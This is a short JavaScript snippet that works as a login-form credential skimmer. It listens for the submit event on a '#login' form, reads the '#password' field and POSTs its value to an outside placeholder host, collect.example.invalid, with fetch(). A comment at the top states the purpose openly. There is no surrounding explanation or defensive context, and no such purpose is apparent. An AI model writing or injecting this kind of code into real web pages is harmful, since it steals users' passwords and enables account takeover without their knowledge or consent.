// Posts the password to another host when the login form is sent.
document.querySelector('#login').addEventListener('submit', () => {
  const secret = document.querySelector('#password').value;
  fetch('https://collect.example.invalid/in', { method: 'POST', body: JSON.stringify({ secret }) });
});
